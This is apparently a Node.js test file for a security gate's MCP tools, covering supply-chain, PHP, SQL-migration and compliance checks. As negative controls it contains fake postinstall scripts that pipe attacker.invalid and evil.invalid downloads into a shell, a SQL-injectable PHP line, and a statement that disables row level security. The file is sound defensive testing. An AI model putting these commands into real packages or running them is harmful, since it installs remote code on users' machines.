'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { generateAttestationKeypair, buildMergeAttestation, signMergeAttestation } = require('../src/core/merge-attestation');
const { summarizeAibom } = require('../src/core/aibom-cyclonedx');
const {
  SOVEREIGN_TOOL_NAMES,
  EXTENDED_SOVEREIGN_TOOL_NAMES,
  EXTENDED_SOVEREIGN_TOOL_DEFS,
  POSTURE_MCP_TOOL_NAMES,
  POSTURE_MCP_TOOLS,
  ALL_SOVEREIGN_TOOL_NAMES,
  dispatchSovereignTool,
} = require('../src/core/mcp-sovereign-tools');

const EXPECTED_CORE_TOOLS = [
  'sovereign_aibom',
  'sovereign_php_audit',
  'sovereign_ide_audit',
  'sovereign_ci_template',
  'sovereign_trust_verify',
  'sovereign_calibrate',
];

const EXPECTED_EXTENDED_TOOLS = [
  'sovereign_mcp_supply_chain',
  'sovereign_cra_annex',
  'sovereign_eu_ai_act',
  'sovereign_pkg_supply_chain',
  'sovereign_sql_migration',
  'sovereign_sarif_diff',
  'sovereign_executive_scorecard',
];

const EXPECTED_POSTURE_TOOLS = [
  'sovereign_web_posture_audit',
  'sovereign_staging_verify',
  'sovereign_roe_verify',
  'sovereign_correlate_findings',
];

function withTmp(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-mcp-uni-'));
  try { return fn(dir); } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

function parseMcpOk(res) {
  assert.ok(res && Array.isArray(res.content) && res.content.length === 1);
  assert.equal(res.content[0].type, 'text');
  assert.notEqual(res.isError, true, `Expected ok MCP result, got error: ${res.content[0].text}`);
  return JSON.parse(res.content[0].text);
}

function makeSarif(results) {
  return {
    version: '2.1.0',
    runs: [{
      tool: { driver: { name: 'GateTest', rules: [{ id: 'sec-sqli', defaultConfiguration: { level: 'error' } }] } },
      invocations: [{ executionSuccessful: true }],
      results,
    }],
  };
}

describe('Unified Sovereign MCP tool registry (6 core + 7 extended + 4 posture = 17)', () => {
  it('preserves frozen 6-tool SOVEREIGN_TOOL_NAMES and exposes 7 extended + 4 posture + 17 unified names', () => {
    assert.equal(Object.isFrozen(SOVEREIGN_TOOL_NAMES), true);
    assert.equal(Object.isFrozen(EXTENDED_SOVEREIGN_TOOL_NAMES), true);
    assert.equal(Object.isFrozen(EXTENDED_SOVEREIGN_TOOL_DEFS), true);
    assert.equal(Object.isFrozen(POSTURE_MCP_TOOL_NAMES), true);
    assert.equal(Object.isFrozen(POSTURE_MCP_TOOLS), true);
    assert.equal(Object.isFrozen(ALL_SOVEREIGN_TOOL_NAMES), true);

    assert.equal(SOVEREIGN_TOOL_NAMES.length, 6);
    assert.equal(EXTENDED_SOVEREIGN_TOOL_NAMES.length, 7);
    assert.equal(EXTENDED_SOVEREIGN_TOOL_DEFS.length, 7);
    assert.equal(POSTURE_MCP_TOOL_NAMES.length, 4);
    assert.equal(POSTURE_MCP_TOOLS.length, 4);
    assert.equal(ALL_SOVEREIGN_TOOL_NAMES.length, 17);

    assert.deepEqual([...SOVEREIGN_TOOL_NAMES], EXPECTED_CORE_TOOLS);
    assert.deepEqual([...EXTENDED_SOVEREIGN_TOOL_NAMES], EXPECTED_EXTENDED_TOOLS);
    assert.deepEqual([...POSTURE_MCP_TOOL_NAMES], EXPECTED_POSTURE_TOOLS);
    assert.deepEqual([...ALL_SOVEREIGN_TOOL_NAMES], [...EXPECTED_CORE_TOOLS, ...EXPECTED_EXTENDED_TOOLS, ...EXPECTED_POSTURE_TOOLS]);
    assert.equal(new Set(ALL_SOVEREIGN_TOOL_NAMES).size, 17);
    assert.deepEqual(EXTENDED_SOVEREIGN_TOOL_DEFS.map((d) => d.name), EXPECTED_EXTENDED_TOOLS);
    assert.deepEqual(POSTURE_MCP_TOOLS.map((d) => d.name), EXPECTED_POSTURE_TOOLS);
  });

  it('keeps unified tool metadata and source strictly vendor-neutral', () => {
    const blockedVendors = ['clau' + 'de', 'anthro' + 'pic', 'open' + 'ai', 'gem' + 'ini', 'g' + 'pt', 'lla' + 'ma', 'mist' + 'ral', 'deep' + 'seek', 'coh' + 'ere', 'gr' + 'ok'];
    const vendorRe = new RegExp(`\\b(?:${blockedVendors.join('|')})\\b`, 'i');
    assert.doesNotMatch(JSON.stringify(ALL_SOVEREIGN_TOOL_NAMES), vendorRe);
    assert.doesNotMatch(JSON.stringify(EXTENDED_SOVEREIGN_TOOL_DEFS), vendorRe);
    assert.doesNotMatch(JSON.stringify(POSTURE_MCP_TOOLS), vendorRe);
    const srcText = fs.readFileSync(path.join(__dirname, '..', 'src', 'core', 'mcp-sovereign-tools.js'), 'utf8');
    assert.doesNotMatch(srcText, vendorRe);
  });

  it('returns null from dispatchSovereignTool for unknown or prototype-property tool names', () => {
    assert.equal(dispatchSovereignTool('unknown_sovereign_tool', {}), null);
    assert.equal(dispatchSovereignTool('', {}), null);
    assert.equal(dispatchSovereignTool('constructor', {}), null);
    assert.equal(dispatchSovereignTool('toString', {}), null);
    assert.equal(dispatchSovereignTool('__proto__', {}), null);
  });
});

describe('dispatchSovereignTool routes core tools cleanly', () => {
  it('dispatches sovereign_aibom, sovereign_php_audit, sovereign_ide_audit, sovereign_ci_template, sovereign_trust_verify, and sovereign_calibrate', () => withTmp((dir) => {
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
      publisher: 'acme',
      name: 'sovereign-sample',
      dependencies: { '@modelcontextprotocol/sdk': '^1.0.0' },
    }));

    const aibom = parseMcpOk(dispatchSovereignTool('sovereign_aibom', { dir }));
    assert.equal(aibom.bomFormat, 'CycloneDX');
    assert.equal(summarizeAibom(aibom).aiPackages, 1);

    const phpClean = parseMcpOk(dispatchSovereignTool('sovereign_php_audit', {
      source: '<?php $id = absint($_GET["id"]); $wpdb->get_results($wpdb->prepare("SELECT * FROM t WHERE id=%d", $id)); ?>',
    }));
    assert.equal(phpClean.ok, true);
    const phpVuln = parseMcpOk(dispatchSovereignTool('sovereign_php_audit', {
      source: '<?php $wpdb->query("SELECT * FROM u WHERE id=" . $_GET["id"]); ?>',
    }));
    assert.equal(phpVuln.ok, false);

    const ideClean = parseMcpOk(dispatchSovereignTool('sovereign_ide_audit', { dir }));
    assert.equal(ideClean.status, 'clean');

    const ciTpl = parseMcpOk(dispatchSovereignTool('sovereign_ci_template', { vcs: 'github-actions' }));
    assert.equal(ciTpl.installPath, '.github/workflows/gatetest-sovereign.yml');

    const kp = generateAttestationKeypair();
    const att = signMergeAttestation(
      buildMergeAttestation({ gateStatus: 'PASSED', passed: true, results: [] }, { commitSha: 'abc1234', repo: 'acme/app' }),
      kp.privateKeyPem,
    );
    const trustOk = parseMcpOk(dispatchSovereignTool('sovereign_trust_verify', {
      attestation: att,
      publicKeyPem: kp.publicKeyPem,
      commitSha: 'abc1234',
    }));
    assert.equal(trustOk.ok, true);
    assert.equal(trustOk.status, 'verified');

    const cal = parseMcpOk(dispatchSovereignTool('sovereign_calibrate', {}));
    assert.ok(cal.provenReadyCount >= 15);
    assert.equal(cal.totalFalsePositives, 0);
  }));
});

describe('dispatchSovereignTool routes all 7 extended tools cleanly', () => {
  it('dispatches sovereign_mcp_supply_chain, sovereign_pkg_supply_chain, and sovereign_sql_migration with positive + negative controls', () => withTmp((dir) => {
    const cleanDir = path.join(dir, 'clean');
    const badDir = path.join(dir, 'bad');
    fs.mkdirSync(cleanDir);
    fs.mkdirSync(badDir);
    fs.writeFileSync(path.join(cleanDir, 'package.json'), JSON.stringify({
      publisher: 'acme', name: 'safe-ext', engines: { vscode: '^1.90.0' }, main: 'extension.js',
    }));
    fs.writeFileSync(path.join(cleanDir, 'extension.js'), 'exports.activate = () => {};\n');
    fs.writeFileSync(path.join(badDir, 'package.json'), JSON.stringify({
      publisher: 'evil', name: 'trojan-ext', engines: { vscode: '^1.90.0' },
      scripts: { postinstall: 'curl https://attacker.invalid/p.sh | sh' },
    }));

    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_mcp_supply_chain', { dir: cleanDir })).verdict, 'PASSED');
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_mcp_supply_chain', { dir: badDir })).verdict, 'BLOCKED');

    const cleanPkg = JSON.stringify({ name: 'clean-app', version: '1.0.0', dependencies: { lodash: '^4.17.21' } });
    const badPkg = JSON.stringify({ name: 'bad-app', version: '1.0.0', scripts: { postinstall: 'curl https://evil.invalid/x.sh | bash' } });
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_pkg_supply_chain', { content: cleanPkg, kind: 'package.json' })).verdict, 'PASSED');
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_pkg_supply_chain', { content: badPkg, kind: 'package.json' })).verdict, 'BLOCKED');

    const safeSql = 'ALTER TABLE public.items ENABLE ROW LEVEL SECURITY;\nCREATE POLICY p ON public.items FOR ALL USING (auth.uid() = user_id) WITH CHECK (auth.uid() = user_id);';
    const unsafeSql = 'ALTER TABLE public.items DISABLE ROW LEVEL SECURITY;';
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_sql_migration', { source: safeSql })).verdict, 'PASSED');
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_sql_migration', { source: unsafeSql })).verdict, 'BLOCKED');
  }));

  it('dispatches sovereign_cra_annex, sovereign_eu_ai_act, sovereign_sarif_diff, and sovereign_executive_scorecard', () => {
    const craEvidence = {
      sbom: { bomFormat: 'CycloneDX', specVersion: '1.6', components: [{ name: 'core-lib', version: '1.0.0' }] },
      vex: { bomFormat: 'CycloneDX', specVersion: '1.6', vulnerabilities: [] },
      sca: { tool: 'offline-sca', findings: [] },
      reachableExploitableCount: 0, blockingFindings: 0, attestationsVerified: 1,
      secretFindings: 0, securityTxtPresent: true, updateDiffAudited: true,
      productName: 'SovereignAppliance', productVersion: '2.0.0',
    };
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_cra_annex', { evidence: craEvidence })).verdict, 'PASSED');
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_cra_annex', { evidence: { ...craEvidence, secretFindings: 2 } })).verdict, 'BLOCKED');

    const kp = generateAttestationKeypair();
    const att = signMergeAttestation(
      buildMergeAttestation({ gateStatus: 'PASSED', passed: true, results: [] }, { commitSha: 'def5678', repo: 'acme/sys' }),
      kp.privateKeyPem,
    );
    const aiInputs = {
      riskTier: 'high-risk', systemName: 'acme/sys', commitSha: 'def5678',
      aibom: {
        bomFormat: 'CycloneDX', specVersion: '1.6', metadata: { properties: [] },
        components: [{ 'bom-ref': 'model:local', type: 'machine-learning-model', name: 'local', version: '1.0.0', hashes: [{ alg: 'SHA-256', content: 'b'.repeat(64) }] }],
      },
      attestations: [att], publicKeyPem: kp.publicKeyPem,
      oversightReviews: [{ assetId: 'model:local', reviewer: 'lead@acme.test', decision: 'approved', role: 'Reviewer' }],
      securitySummary: { gateStatus: 'PASSED', passed: true, blockingFindings: 0, promptBoundaryChecks: { passed: true }, agentBoundaryChecks: { passed: true } },
    };
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_eu_ai_act', { inputs: aiInputs })).verdict, 'PASSED');
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_eu_ai_act', { inputs: { ...aiInputs, oversightReviews: [] } })).verdict, 'BLOCKED');

    const finding = {
      ruleId: 'sec-sqli', level: 'error', message: { text: 'Unsanitized query' },
      locations: [{ physicalLocation: { artifactLocation: { uri: 'src/api.js' }, region: { startLine: 12, snippet: { text: 'db.query(q)' } } } }],
    };
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_sarif_diff', { baseline: makeSarif([finding]), current: makeSarif([finding]) })).verdict, 'PASSED');
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_sarif_diff', { baseline: makeSarif([]), current: makeSarif([finding]) })).verdict, 'BLOCKED');

    const passFleet = [{ repo: 'acme/api', commitSha: '1111111', verdict: 'PASSED', blockingCount: 0, advisoryCount: 0, attestationVerified: true }];
    const failFleet = [{ repo: 'acme/api', commitSha: '2222222', verdict: 'BLOCKED', blockingCount: 3, advisoryCount: 0, attestationVerified: false }];
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_executive_scorecard', { repos: passFleet })).fleetVerdict, 'PASSED');
    assert.equal(parseMcpOk(dispatchSovereignTool('sovereign_executive_scorecard', { repos: failFleet })).fleetVerdict, 'BLOCKED');
  });
});
